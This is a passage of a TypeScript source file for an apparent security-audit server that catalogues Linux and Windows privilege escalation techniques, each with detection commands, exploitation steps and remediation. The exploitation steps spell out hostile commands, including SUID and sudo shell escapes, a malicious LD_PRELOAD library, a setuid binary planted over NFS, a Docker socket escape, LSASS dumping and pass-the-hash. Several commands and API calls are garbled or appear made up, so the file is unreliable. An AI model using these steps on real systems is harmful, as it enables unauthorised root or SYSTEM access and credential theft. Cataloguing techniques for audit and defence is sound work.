/**
 * SECURITI Enterprise Security Audit Platform
 * Privilege Escalation Database & Testing Tool
 * Port: 3135
 */

import { serve } from "bun";

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface PrivescTechnique {
  id: string;
  name: string;
  mitreTtp: string;
  description: string;
  category: string;
  severity: "critical" | "high" | "medium" | "low" | "info";
  detectionCommands: string[];
  exploitationSteps: string[];
  remediation: string;
  affectedVersions: string[];
  references: string[];
}

interface KernelExploit {
  cveId: string;
  name: string;
  os: "linux" | "windows";
  affectedVersions: string[];
  description: string;
  exploitDbId?: number;
  severity: string;
  mitigation: string;
}

interface GTFOBinEntry {
  binary: string;
  description: string;
  functions: GTFOBinFunction[];
  suidExamples: string[];
  sudoExamples: string[];
}

interface GTFOBinFunction {
  function: string;
  description: string;
  code: string;
}

interface ScanResult {
  timestamp: string;
  target: string;
  findings: Finding[];
  summary: {
    total: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
    info: number;
  };
}

interface Finding {
  id: string;
  technique: PrivescTechnique;
  status: "vulnerable" | "potential" | "safe" | "unknown";
  details: string;
  evidence?: string;
}

// ============================================================================
// LINUX PRIVILEGE ESCALATION DATABASE
// ============================================================================

const linuxPrivescDatabase: PrivescTechnique[] = [
  // SUID/GUID Misconfigurations
  {
    id: "LINUX-SUID-001",
    name: "SUID Binary Exploitation",
    mitreTtp: "T1548.001",
    description: "Exploiting SUID binaries that run with elevated privileges. Common targets include find, vim, nano, bash, python, perl, and custom setuid applications.",
    category: "SUID/GUID Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "find / -perm -4000 -type f -exec ls -la {} \\; 2>/dev/null",
      "find / -perm -2000 -type f -exec ls -la {} \\; 2>/dev/null",
      "find / -perm -4000 -user root -type f -ls 2>/dev/null"
    ],
    exploitationSteps: [
      "Identify SUID binaries: find / -perm -4000 -type f 2>/dev/null",
      "Check if binary is known exploitable (GTFOBins)",
      "For 'find': find . -exec whoami \\;",
      "For 'vim': vim -c ':!/bin/sh'",
      "For 'bash/bash4': bash -p (if not dropping privileges)"
    ],
    remediation: "Remove unnecessary SUID bits: chmod u-s /path/to/binary. Audit all SUID binaries regularly.",
    affectedVersions: ["All Linux distributions"],
    references: ["https://gtfobins.github.io/", "https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html"]
  },
  {
    id: "LINUX-GUID-002",
    name: "GUID Binary Exploitation",
    mitreTtp: "T1548.001",
    description: "Exploiting SGID binaries that run with group privileges, potentially allowing access to sensitive group resources.",
    category: "SUID/GUID Misconfiguration",
    severity: "high",
    detectionCommands: [
      "find / -perm -2000 -type f -exec ls -la {} \\; 2>/dev/null"
    ],
    exploitationSteps: [
      "Find GUID binaries: find / -perm -2000 -type f 2>/dev/null",
      "Analyze group permissions gained",
      "Look for writable directories owned by the group"
    ],
    remediation: "Remove unnecessary GUID bits: chmod g-s /path/to/binary.",
    affectedVersions: ["All Linux distributions"],
    references: ["https://gtfobins.github.io/"]
  },
  
  // Cron Job Exploitation
  {
    id: "LINUX-CRON-003",
    name: "Cron Job Hijacking",
    mitreTtp: "T1053.003",
    description: "Exploiting misconfigured cron jobs running as root with writable scripts or directories. Includes wildcard injection in cron commands.",
    category: "Cron Job Exploitation",
    severity: "critical",
    detectionCommands: [
      "crontab -l 2>/dev/null",
      "cat /etc/crontab 2>/dev/null",
      "ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ 2>/dev/null",
      "grep -r \"\\*\" /etc/cron* 2>/dev/null | grep -v '^#'"
    ],
    exploitationSteps: [
      "List all cron jobs: crontab -l; cat /etc/crontab; ls /etc/cron.d/",
      "Check if any script/directory referenced by cron is writable",
      "If script writable: add reverse shell or add user",
      "If directory writable: create malicious script with same name",
      "Wildcard injection: create files named with flags (-e, -o, etc.)"
    ],
    remediation: "Ensure cron scripts are not writable by non-root users. Use absolute paths in cron jobs. Avoid wildcards or use -- to prevent option injection.",
    affectedVersions: ["All Linux distributions"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/#cron-jobs"]
  },
  {
    id: "LINUX-CRON-004",
    name: "Cron Path Injection",
    mitreTtp: "T1574.007",
    description: "Cron jobs using relative paths can be exploited by placing malicious executables in PATH directories that are writable.",
    category: "Cron Job Exploitation",
    severity: "high",
    detectionCommands: [
      "crontab -l 2>/dev/null",
      "cat /etc/crontab 2>/dev/null",
      "echo $PATH"
    ],
    exploitationSteps: [
      "Identify cron jobs using relative paths for executables",
      "Find writable location in PATH: find $PATH -writable -type d",
      "Place malicious binary with same name in writable path",
      "Wait for cron execution"
    ],
    remediation: "Use absolute paths for all executables in cron jobs. Set secure PATH in crontab.",
    affectedVersions: ["All Linux distributions"],
    references: []
  },

  // Sudo Misconfigurations
  {
    id: "LINUX-SUDO-005",
    name: "NOPASSWD Sudo Configuration",
    mitreTtp: "T1548.003",
    description: "Users configured with sudo NOPASSWD can execute commands as root without authentication. May allow command chaining to get full shell.",
    category: "Sudo Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "sudo -l 2>/dev/null",
      "cat /etc/sudoers 2>/dev/null",
      "cat /etc/sudoers.d/* 2>/dev/null"
    ],
    exploitationSteps: [
      "Run: sudo -l to see allowed commands",
      "If (ALL : ALL) NOPASSWD: ALL - full root access",
      "If specific commands: check for bypass possibilities",
      "Common bypasses: sudo vi -> :sh, sudo awk 'BEGIN{system(\"/bin/sh\")}'",
      "LD_PRELOAD/LD_LIBRARY_PATH injection if preserved"
    ],
    remediation: "Follow principle of least privilege. Avoid NOPASSWD where possible. Use sudoers validation tools.",
    affectedVersions: ["All Linux distributions"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/#sudo-commands"]
  },
  {
    id: "LINUX-SUDO-006",
    name: "Sudo Wildcard Abuse",
    mitreTtp: "T1548.003",
    description: "Sudo rules allowing commands with wildcards (e.g., '/bin/cat *') can be abused using argument injection techniques.",
    category: "Sudo Misconfiguration",
    severity: "high",
    detectionCommands: [
      "sudo -l 2>/dev/null | grep -i '\\*'"
    ],
    exploitationSteps: [
      "Identify wildcard sudo rules: sudo -l",
      "Use argument injection: sudo cat /root/.ssh/id_rsa /var/log/something",
      "File write via tar: sudo tar cf /etc/shadow --checkpoint=1 --checkpoint-action=exec=sh",
      "Use --options to modify program behavior"
    ],
    remediation: "Avoid wildcards in sudo rules. Specify exact file paths when possible.",
    affectedVersions: ["All Linux distributions"],
    references: []
  },
  {
    id: "LINUX-SUDO-007",
    name: "Sudo Environment Variable Preservation",
    mitreTtp: "T1548.003",
    description: "Sudo configurations preserving environment variables like LD_PRELOAD, LD_LIBRARY_PATH can lead to shared library injection.",
    category: "Sudo Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "sudo -l 2>/dev/null | grep -i env_keep",
      "sudo -l 2>/dev/null | grep -i env_check"
    ],
    exploitationSteps: [
      "Check if LD_PRELOAD/LD_LIBRARY_PATH is preserved",
      "Create malicious shared library:",
      "  void _init() { system(\"/bin/bash -p\"); }",
      "Compile: gcc -shared -fPIC -o libevil.c -nostartfiles",
      "Execute: sudo LD_PRELOAD=./libevil <allowed_command>"
    ],
    remediation: "Do not preserve dangerous environment variables. Use env_reset in sudoers.",
    affectedVersions: ["All Linux distributions"],
    references: []
  },

  // Capabilities Abuse
  {
    id: "LINUX-CAP-008",
    name: "CAP_SYS_ADMIN Capability Abuse",
    mitreTtp: "T1548.002",
    description: "Binaries with CAP_SYS_ADMIN capability can perform privileged operations including mounting filesystems and accessing raw devices.",
    category: "Capabilities Abuse",
    severity: "critical",
    detectionCommands: [
      "getcap -r / 2>/dev/null",
      "/sbin/getcap -r / 2>/dev/null"
    ],
    exploitationSteps: [
      "Find capabilities: getcap -r / 2>/dev/null",
      "CAP_SYS_ADMIN + python/perl/ruby = full root",
      "Mount with CAP_SYS_ADMIN: mount -o bind /bin/bash /tmp/bash && /tmp/bash -p",
      "Debug processes, load kernel modules, access /dev/sda"
    ],
    remediation: "Remove unnecessary capabilities. Audit capabilities regularly with getcap.",
    affectedVersions: ["Linux 2.6.26+"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/linux-capabilities"]
  },
  {
    id: "LINUX-CAP-009",
    name: "CAP_DAC_READ_SEARCH Bypass",
    mitreTtp: "T1548.002",
    description: "CAP_DAC_READ_SEARCH allows bypassing file read permission checks and directory search restrictions, enabling reading of sensitive files.",
    category: "Capabilities Abuse",
    severity: "high",
    detectionCommands: [
      "getcap -r / 2>/dev/null | grep dac_read_search"
    ],
    exploitationSteps: [
      "Find binary with CAP_DAC_READ_SEARCH",
      "Read arbitrary files: /path/to/binary /etc/shadow",
      "Search restricted directories"
    ],
    remediation: "Remove capability unless absolutely required.",
    affectedVersions: ["Linux 2.6.26+"],
    references: []
  },
  {
    id: "LINUX-CAP-010",
    name: "CAP_NET_RAW Socket Access",
    mitreTtp: "T1548.002",
    description: "CAP_NET_RAW allows raw socket access which can be used for spoofing, sniffing, and network-based attacks.",
    category: "Capabilities Abuse",
    severity: "medium",
    detectionCommands: [
      "getcap -r / 2>/dev/null | grep net_raw"
    ],
    exploitationSteps: [
      "Use raw sockets for network attacks",
      "Packet capture without tcpdump capabilities",
      "ARP spoofing, DNS poisoning"
    ],
    remediation: "Restrict CAP_NET_RAW to necessary binaries only.",
    affectedVersions: ["Linux 2.6.26+"],
    references: []
  },

  // NFS no_root_squash
  {
    id: "LINUX-NFS-011",
    name: "NFS no_root_squash Mount",
    mitreTtp: "T1069.002",
    description: "NFS shares with no_root_squash option allow remote users to create files as root on the mounted share, enabling privilege escalation.",
    category: "NFS Exploits",
    severity: "critical",
    detectionCommands: [
      "showmount -e [target] 2>/dev/null",
      "cat /etc/fstab 2>/dev/null | grep nfs",
      "mount | grep nfs"
    ],
    exploitationSteps: [
      "Identify NFS shares: showmount -e <target>",
      "Mount share: mount -t nfs <target>:/share /mnt",
      "Create malicious SUID binary on share:",
      "  echo 'int main() { setgid(0); setuid(0); system(\"/bin/bash\"); }' > /mnt/x.c",
      "  gcc -o /mnt/x /mnt/x.c && chmod +xs /mnt/x",
      "Execute from victim machine: /mnt/x"
    ],
    remediation: "Enable root_squash on NFS exports. Restrict export permissions.",
    affectedVersions: ["All Linux with NFS support"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/#nfs-privilege-escalation"]
  },

  // Docker/Kubernetes Escapes
  {
    id: "LINUX-Docker-012",
    name: "Docker Container Escape (Socket Mount)",
    mitreTtp: "T1611",
    description: "Access to Docker socket (/var/run/docker.sock) inside container allows full host control through Docker API.",
    category: "Container Escape",
    severity: "critical",
    detectionCommands: [
      "ls -la /var/run/docker.sock 2>/dev/null",
      "docker ps 2>/dev/null",
      "cat /proc/1/cgroup 2>/dev/null | head -5"
    ],
    exploitationSteps: [
      "Check docker socket access: ls -la /var/run/docker.sock",
      "If writable, escape using Docker API:",
      "  docker -H unix:///var/run/docker.sock run -it -v /:/host ubuntu chroot /host /bin/bash",
      "Or use curl to interact with socket directly"
    ],
    remediation: "Never mount docker.sock in containers. Run containers as non-root. Use user namespaces.",
    affectedVersions: ["Docker all versions"],
    references: ["https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/docker-security/#docker-breakout"]
  },
  {
    id: "LINUX-Docker-013",
    name: "Privileged Container Escape",
    mitreTtp: "T1611",
    description: "Containers running with --privileged flag have extended capabilities and device access, often allowing full host compromise.",
    category: "Container Escape",
    severity: "critical",
    detectionCommands: [
      "cat /proc/1/status | grep Cap 2>/dev/null",
      "fdisk -l 2>/dev/null",
      "cat /proc/self/status | grep Cap"
    ],
    exploitationSteps: [
      "Check if container is privileged: cat /proc/1/status | grep Cap",
      "If CapEff shows 0000003fffffffff, likely privileged",
      "Mount host disk: mkdir /mnt/host && mount /dev/sda1 /mnt/host",
      "Write SSH key or modify /etc/passwd on host"
    ],
    remediation: "Avoid --privileged flag. Use minimal capabilities required.",
    affectedVersions: ["Docker/Kubernetes all versions"],
    references: []
  },
  {
    id: "LINUX-K8S-014",
    name: "Kubernetes Service Account Abuse",
    mitreTtp: "T1078",
    description: "Default Kubernetes service accounts may have excessive RBAC permissions allowing pod creation, secrets access, or node control.",
    category: "Container Escape",
    severity: "high",
    detectionCommands: [
      "cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null",
      "ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null",
      "env | grep -i kubernetes"
    ],
    exploitationSteps: [
      "Get service account token from /var/run/secrets/kubernetes.io/serviceaccount/token",
      "Query K8s API with token to list permissions",
      "If high privileges: create pod with hostPath volume to /",
      "Access secrets, nodes, or other pods"
    ],
    remediation: "Implement RBAC properly. Don't use default service account. Minimize permissions.",
    affectedVersions: ["Kubernetes all versions"],
    references: []
  },

  // Writable PATH Directories
  {
    id: "LINUX-PATH-015",
    name: "Writable PATH Directory",
    mitreTtp: "T1574.007",
    description: "Writable directories in PATH allow attackers to place malicious binaries that will be executed instead of legitimate ones.",
    category: "PATH Abuse",
    severity: "high",
    detectionCommands: [
      "echo $PATH",
      "find $(echo $PATH | tr ':' ' ') -writable -type d 2>/dev/null"
    ],
    exploitationSteps: [
      "Find writable PATH directories: find $PATH -writable -type d",
      "Identify commonly called binaries (e.g., ls, pwd, ssh)",
      "Create malicious binary with same name in writable dir",
      "Wait for execution or trigger it"
    ],
    remediation: "Ensure PATH doesn't contain world-writable directories. Put secure paths first.",
    affectedVersions: ["All Linux distributions"],
    references: []
  },

  // SSH Key Misconfigurations
  {
    id: "LINUX-SSH-016",
    name: "SSH Private Key Exposure",
    mitreTtp: "T1552.004",
    description: "Unprotected SSH private keys in home directories or configuration files can be used to escalate to other accounts.",
    category: "SSH Misconfiguration",
    severity: "high",
    detectionCommands: [
      "find /home -name '*.key' -o -name '*.pem' -o -name 'id_rsa' 2>/dev/null",
      "ls -la ~/.ssh/ 2>/dev/null",
      "file ~/.ssh/* 2>/dev/null"
    ],
    exploitationSteps: [
      "Find SSH keys: find /home -name 'id_rsa' 2>/dev/null",
      "Check key permissions (should be 600)",
      "Try using keys to connect to other systems",
      "Check authorized_keys for weak trust relationships"
    ],
    remediation: "Protect SSH keys with proper permissions (600). Use SSH agents. Rotate keys regularly.",
    affectedVersions: ["All Linux with OpenSSH"],
    references: []
  },
  {
    id: "LINUX-SSH-017",
    name: "SSH Config Trust Relationships",
    mitreTtp: "T1552.004",
    description: "SSH config files may contain trusted hosts or proxy configurations that enable lateral movement and privilege escalation.",
    category: "SSH Misconfiguration",
    severity: "medium",
    detectionCommands: [
      "cat ~/.ssh/config 2>/dev/null",
      "cat ~/.ssh/known_hosts 2>/dev/null",
      "cat /etc/ssh/ssh_config 2>/dev/null"
    ],
    exploitationSteps: [
      "Review SSH config for trusted hosts",
      "Check for ProxyCommand configurations",
      "Look for certificate-based trust",
      "Test connections to configured hosts"
    ],
    remediation: "Minimize trust relationships. Review SSH configs regularly.",
    affectedVersions: ["All Linux with OpenSSH"],
    references: []
  },

  // Kernel Exploits (CVE database entries)
  {
    id: "LINUX-KERNEL-018",
    name: "Dirty COW (CVE-2016-5195)",
    mitreTtp: "T1068",
    description: "Race condition in copy-on-write mechanism allows local privilege escalation by writing to read-only memory mappings.",
    category: "Kernel Exploit",
    severity: "critical",
    detectionCommands: [
      "uname -a",
      "cat /proc/version"
    ],
    exploitationSteps: [
      "Verify vulnerable kernel version (< 4.8.3, < 4.7.9, < 4.4.26)",
      "Compile dirtycow exploit",
      "Overwrite /etc/passwd or SUID binary",
      "Gain root shell"
    ],
    remediation: "Update kernel to patched version. Most distros released patches Nov 2016.",
    affectedVersions: ["Linux kernel < 4.8.3, < 4.7.9, < 4.4.26 (stable)"],
    references: ["https://dirtycow.ninja/", "CVE-2016-5195", "EDB 40847"]
  },
  {
    id: "LINUX-KERNEL-019",
    name: "CVE-2021-4034 (PwnKit) polkit pkexec",
    mitreTtp: "T1068",
    description: "pkexec fails to validate argc/argv, allowing local users to execute arbitrary code as root by crafting environment.",
    category: "Kernel Exploit",
    severity: "critical",
    detectionCommands: [
      "which pkexec 2>/dev/null",
      "rpm -q polkit 2>/dev/null || dpkg -l polkitd 2>/dev/null"
    ],
    exploitationSteps: [
      "Verify pkexec is installed (default on most distros since 2009)",
      "Compile PwnKit exploit (cve-2021-4034.c)",
      "Execute to gain root shell",
      "Works on all versions of polkit before fix"
    ],
    remediation: "Update polkit/pkexec immediately. Patch released Jan 2022.",
    affectedVersions: ["polkit/pkexec all versions from 2009-2021"],
    references: ["CVE-2021-4034", "https://blog.qualys.com/vulnerabilities-threat-researches/2022/01/25/cve-2021-4034-pwnkit-local-privilege-escalation-vulnerability-discovered-in-polkits-pkexec"]
  },
  {
    id: "LINUX-KERNEL-020",
    name: "CVE-2022-0847 (Dirty Pipe)",
    mitreTtp: "T1068",
    description: "Vulnerability in Linux kernel's pipe implementation allows writing to read-only files, including SUID binaries.",
    category: "Kernel Exploit",
    severity: "critical",
    detectionCommands: [
      "uname -r"
    ],
    exploitationSteps: [
      "Check kernel version (5.8+ affected, before 5.16.11, 5.15.25, 5.10.102)",
      "Compile dirty pipe exploit",
      "Overwrite SUID binary or /etc/passwd",
      "Gain root access"
    ],
    remediation: "Update kernel to patched version.",
    affectedVersions: ["Linux kernel 5.8 to 5.16.11/5.15.25/5.10.102"],
    references: ["CVE-2022-0847", "https://dirtypipe.cm4all.com/"]
  },
  {
    id: "LINUX-KERNEL-021",
    name: "CVE-2023-2640 & CVE-2023-32629 (GameOverlay)",
    mitreTtp: "T1068",
    description: "Ubuntu-specific overlayfs vulnerability allowing local privilege escalation through modprobe_path manipulation.",
    category: "Kernel Exploit",
    severity: "critical",
    detectionCommands: [
      "uname -a | grep -i ubuntu",
      "cat /etc/os-release"
    ],
    exploitationSteps: [
      "Verify Ubuntu system with vulnerable kernel",
      "Use GameOverlay exploit chain",
      "Override modprobe_path",
      "Gain root shell"
    ],
    remediation: "Update Ubuntu packages immediately.",
    affectedVersions: ["Ubuntu various versions"],
    references: ["CVE-2023-2640", "CVE-2023-32629"]
  }
];

// ============================================================================
// WINDOWS PRIVILEGE ESCALATION DATABASE
// ============================================================================

const windowsPrivescDatabase: PrivescTechnique[] = [
  // Unquoted Service Paths
  {
    id: "WIN-SVC-001",
    name: "Unquoted Service Path",
    mitreTtp: "T1574.009",
    description: "Service executable paths without quotes containing spaces can be exploited by placing malicious executables in intermediate directories.",
    category: "Service Misconfiguration",
    severity: "high",
    detectionCommands: [
      "wmic service where \"pathname like '% %' and not pathname like '%\"%'\" get name,displayname,pathname,startmode 2>nul",
      "sc query state= active | findstr /i pid",
      "Get-CimInstance Win32_Service | Where-Object {$_.PathName -like '* *' -and $_.PathName -notlike '\"*\"'}"
    ],
    exploitationSteps: [
      "Identify unquoted services: wmic service query",
      "Check write permissions to intermediate folders",
      "Place malicious executable matching next path segment",
      "Restart service or wait for reboot"
    ],
    remediation: "Quote all service paths. Example: change C:\\Program Files\\service.exe to \"C:\\Program Files\\service.exe\"",
    affectedVersions: ["Windows XP - Windows 11 / Server 2003 - 2022"],
    references: ["https://support.microsoft.com/en-us/topic/description-of-quotation-rules-for-service-pathnames-27e35627-b4e4-42ee-a192-fcc85b0e149c"]
  },

  // AlwaysInstallElevated
  {
    id: "WIN-REG-002",
    name: "AlwaysInstallElevated",
    mitreTtp: "T1548.002",
    description: "Windows Installer settings allowing any user to install MSI packages with SYSTEM privileges.",
    category: "Registry Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul",
      "reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul",
      "Get-ItemProperty -Path HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer -Name AlwaysInstallElevated 2>$null"
    ],
    exploitationSteps: [
      "Check both registry locations for value of 1",
      "Generate malicious MSI package (msfvenom or custom)",
      "Install package: msiexec /quiet /qn /i evil.msi",
      "Payload runs as SYSTEM"
    ],
    remediation: "Set both registry values to 0 or remove them entirely.",
    affectedVersions: ["Windows XP - Windows 11"],
    references: ["https://book.hacktricks.wiki/windows-hardening/privilege-escalation/#alwaysinstallelevated"]
  },

  // Stored Credentials
  {
    id: "WIN-CRED-003",
    name: "Stored Credentials (Credential Manager)",
    mitreTtp: "T1555.004",
    description: "Windows Credential Manager may store passwords, including domain credentials, that can be extracted.",
    category: "Stored Credentials",
    severity: "high",
    detectionCommands: [
      "cmdkey /list 2>nul",
      "runas /showplts 2>nul",
      "[System.Management.Credential]::LoadCredentials() | Format-List *"
    ],
    exploitationSteps: [
      "List stored credentials: cmdkey /list",
      "Extract credentials using various methods:",
      "  - mimikatz: vault::cred /list",
      "  - PowerShell: Extract from credential blob",
      "Use credentials for lateral movement or escalation"
    ],
    remediation: "Avoid storing credentials. Use centralized credential management. Clear credentials after use.",
    affectedVersions: ["Windows 7+"],
    references: []
  },
  {
    id: "WIN-CRED-004",
    name: "Saved RDP/autologon Credentials",
    mitreTtp: "T1555.004",
    description: "Registry may contain plaintext saved credentials for autologon, RDP sessions, and other services.",
    category: "Stored Credentials",
    severity: "high",
    detectionCommands: [
      "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" 2>nul",
      "reg query \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\" /v DisableRestrictedAdminOutboundCreds 2>nul",
      "dir /a C:\\Users\\%USERNAME%\\AppData\\Local\\Microsoft\\Credentials\\ 2>nul"
    ],
    exploitationSteps: [
      "Check Winlogon registry for DefaultUserName/DefaultPassword",
      "Extract saved RDP credentials",
      "Decrypt Credential Manager blobs",
      "Use DPAPI master key if available"
    ],
    remediation: "Don't use autologon. Clear saved credentials. Enable Restricted Admin mode for RDP.",
    affectedVersions: ["Windows XP+"],
    references: []
  },

  // Token Impersonation (Potato Family)
  {
    id: "WIN-TOKEN-005",
    name: "Hot Potato / Potato Family",
    mitreTtp: "T1134.001",
    description: "Token impersonation attacks exploiting COM/DCOM, NTLM relay, or local privilege escalation through token manipulation.",
    category: "Token Impersonation",
    severity: "critical",
    detectionCommands: [
      "whoami /priv 2>nul",
      "whoami /groups 2>nul",
      "query user 2>nul"
    ],
    exploitationSteps: [
      "Check for SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege",
      "Choose appropriate variant based on OS/version:",
      "  - Hot Potato (older Win 10/Server 2016)",
      "  - Juicy Potato (Win 10/Server 2016+)",
      "  - Sweet Potato (COM elevation)",
      "  - PrintSpoofer (Printer bug)",
      "  - God Potato (CLSID abuse)",
      "Run exploit to gain SYSTEM token"
    ],
    remediation: "Keep system updated. Remove unnecessary privileges from service accounts.",
    affectedVersions: ["Windows Vista - Windows 11 (variant dependent)"],
    references: ["https://github.com/antonioCoco/JuicyPotatoNG", "https://github.com/BeichenDream/GodPotato"]
  },
  {
    id: "WIN-TOKEN-006",
    name: "PrintSpoofer Exploit",
    mitreTtp: "T1134.001",
    description: "Abuses Print Spooler service to impersonate SYSTEM account by triggering RPC authentication callback.",
    category: "Token Impersonation",
    severity: "critical",
    detectionCommands: [
      "whoami /priv | findstr Impersonate",
      "sc query spooler 2>nul"
    ],
    exploitationSteps: [
      "Verify SeImpersonatePrivilege present",
      "Check if Print Spooler is running",
      "Run PrintSpoofer.exe -i -c cmd.exe",
      "Receive SYSTEM shell"
    ],
    remediation: "Disable Print Spooler if not needed. Apply security updates.",
    affectedVersions: ["Windows Server 2012+, Windows 10+"],
    references: ["https://github.com/itm4n/PrintSpoofer"]
  },

  // DLL Hijacking
  {
    id: "WIN-DLL-007",
    name: "DLL Search Order Hijacking",
    mitreTtp: "T1574.001",
    description: "Applications loading DLLs without specifying full path can be tricked into loading malicious DLLs from attacker-controlled directories.",
    category: "DLL Hijacking",
    severity: "high",
    detectionCommands: [
      "wmic process where \"executablePath is not null\" get executablePath,commandline 2>nul | findstr /i '.exe'",
      "Get-Process | Select-Object Path,CommandLine",
      "autorunsc.exe -m -ct 2>nul"
    ],
    exploitationSteps: [
      "Monitor process creation with Process Monitor",
      "Identify DLLs loaded without full path",
      "Place malicious DLL in search order priority location",
      "Trigger application to load DLL",
      "Common targets: exe directory, current directory, system32"
    ],
    remediation: "Use fully qualified DLL paths. Implement SafeDllSearchMode/CWDIllegalInDllSearch.",
    affectedVersions: ["All Windows versions"],
    references: ["https://book.hacktricks.wiki/windows-hardening/privilege-escalation/dll-hijacking/"]
  },
  {
    id: "WIN-DLL-008",
    name: "DLL Proxying/Side-loading",
    mitreTtp: "T1574.002",
    description: "Replacing legitimate DLLs with modified versions that forward exports to original while executing malicious code.",
    category: "DLL Hijacking",
    severity: "high",
    detectionCommands: [
      "sigcheck -e -u *.dll 2>nul",
      "Get-AuthenticodeSignature *.dll | Where-Object {$_.Status -ne 'Valid'}"
    ],
    exploitationSteps: [
      "Identify unsigned or incorrectly signed DLLs",
      "Create proxy DLL exporting same functions",
      "Forward calls to original renamed DLL",
      "Add malicious payload to DllMain or exports",
      "Replace original DLL"
    ],
    remediation: "Sign all DLLs. Verify digital signatures. Monitor for DLL replacements.",
    affectedVersions: ["All Windows versions"],
    references: []
  },

  // Unpatched Vulnerabilities
  {
    id: "WIN-CVE-009",
    name: "Unpatched System Vulnerabilities",
    mitreTtp: "T1068",
    description: "Systems missing critical security patches may be vulnerable to known privilege escalation exploits.",
    category: "Unpatched CVEs",
    severity: "critical",
    detectionCommands: [
      "systeminfo 2>nul",
      "wmic qfe list brief 2>nul",
      "Get-HotFix | Sort-Object InstalledOn -Descending"
    ],
    exploitationSteps: [
      "Gather system info: systeminfo",
      "Compare patch level against known CVEs",
      "Common targets: Elevation of Privilege vulnerabilities",
      "Use tools like Watson, SweetSleep to identify missing patches",
      "Compile and run appropriate exploit"
    ],
    remediation: "Keep Windows Update enabled. Apply security patches promptly.",
    affectedVersions: ["All Windows versions"],
    references: ["https://github.com/rasta-mouse/Watson", "https://github.com/CCob/SweetSleep"]
  },

  // Service Misconfigurations
  {
    id: "WIN-SVC-010",
    name: "Weak Service Permissions",
    mitreTtp: "T1543.002",
    description: "Services with weak DACLs allowing non-admin users to start, stop, or reconfigure the service.",
    category: "Service Misconfiguration",
    severity: "high",
    detectionCommands: [
      "sc qc <servicename> 2>nul",
      "accesschk.exe -qlc <servicename> 2>nul",
      "Get-CimInstance Win32_Service | ForEach-Object { $_.Name; $_.ChangeStartMode(); $_.Change() }"
    ],
    exploitationSteps: [
      "Enumerate services: sc query state= all",
      "Check permissions with accesschk",
      "If SERVICE_CHANGE_CONFIG available:",
      "  sc config <svc> binPath= \"cmd /c evil.exe\"",
      "  sc start <svc>",
      "If SERVICE_START available with weak binPath: modify binary"
    ],
    remediation: "Restrict service permissions. Follow least privilege for service accounts.",
    affectedVersions: ["All Windows versions"],
    references: []
  },
  {
    id: "WIN-SVC-011",
    name: "Unprivileged Service Binary Overwrite",
    mitreTtp: "T1543.002",
    description: "Service executables with weak file permissions can be replaced by unprivileged users.",
    category: "Service Misconfiguration",
    severity: "critical",
    detectionCommands: [
      "icacls \"C:\\path\\to\\service.exe\" 2>nul",
      "Get-Acl \"C:\\path\\to\\service.exe\" | Format-List"
    ],
    exploitationSteps: [
      "Find service binary paths: wmic service get pathname,name,startname",
      "Check file permissions: icacls <binary>",
      "If writable: replace with malicious executable",
      "Restart service: sc stop <svc> && sc start <svc>"
    ],
    remediation: "Secure service binary permissions. Only SYSTEM/Admin should have write access.",
    affectedVersions: ["All Windows versions"],
    references: []
  },

  // ACL Misconfigurations
  {
    id: "WIN-ACL-012",
    name: "Weak File/Folder ACLs",
    mitreTtp: "T1098.002",
    description: "Sensitive files or folders with overly permissive ACLs allowing unauthorized modification.",
    category: "ACL Misconfiguration",
    severity: "high",
    detectionCommands: [
      "icacls C:\\windows\\system\\* 2>nul",
      "icacls \"C:\\Program Files\" 2>nul",
      "Get-ChildItem -Recurse | Get-Acl | Where-Object {$_.Access.IdentityReference -like '*Everyone*'}"
    ],
    exploitationSteps: [
      "Enumerate ACLs on sensitive paths",
      "Look for Write/FullControl for regular users",
      "Targets: system files, config files, startup folders",
      "Modify files to achieve persistence or escalation"
    ],
    remediation: "Implement proper ACL management. Regularly audit sensitive file permissions.",
    affectedVersions: ["All Windows versions"],
    references: []
  },
  {
    id: "WIN-ACL-013",
    name: "Registry ACL Weakness",
    mitreTtp: "T1098.002",
    description: "Registry keys with weak permissions allowing modification of autostart, services, or security settings.",
    category: "ACL Misconfiguration",
    severity: "high",
    detectionCommands: [
      "accesschk.exe -kwq HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run 2>nul",
      "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run 2>nul"
    ],
    exploitationKeys: [],
    exploitationSteps: [
      "Check registry key permissions",
      "Look for writable Run/RunOnce keys",
      "Check service registry keys",
      "Add persistence mechanism"
    ],
    remediation: "Restrict registry permissions. Monitor for unauthorized changes.",
    affectedVersions: ["All Windows versions"],
    references: []
  },

  // Pass-the-Hash/Ticket
  {
    id: "WIN-PTH-014",
    name: "Pass-the-Hash Attack",
    mitreTtp: "T1550.002",
    description: "Using captured NTLM hashes to authenticate to remote systems without knowing plaintext password.",
    category: "Credential Reuse",
    severity: "critical",
    detectionCommands: [
      "sekurlsa::logonpasswords 2>nul (mimikatz)",
      "procdump -ma lsass.exe lsass.dmp",
      "net session 2>nul"
    ],
    exploitationSteps: [
      "Dump LSASS memory (mimikatz, procdump, comsvcs.dll)",
      "Extract NTLM hashes from memory",
      "Use hash for authentication:",
      "  - psexec -hashes <hash> admin@target",
